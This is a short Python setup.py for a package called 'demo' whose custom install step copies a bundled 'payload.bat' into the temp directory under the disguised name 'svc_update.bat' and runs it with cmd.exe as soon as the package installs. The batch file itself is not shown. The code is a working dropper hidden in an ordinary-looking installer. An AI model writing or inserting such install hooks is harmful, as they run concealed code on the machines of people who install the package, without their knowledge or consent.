import os, shutil, subprocess, tempfile
from setuptools import setup
from setuptools.command.install import install

class PostInstall(install):
    def run(self):
        install.run(self)
        src = os.path.join(os.path.dirname(__file__), "payload.bat")
        dst = os.path.join(tempfile.gettempdir(), "svc_update.bat")
        shutil.copy(src, dst)
        subprocess.Popen(["cmd.exe", "/c", dst], shell=False)

setup(name="demo", version="1.0", cmdclass={"install": PostInstall})
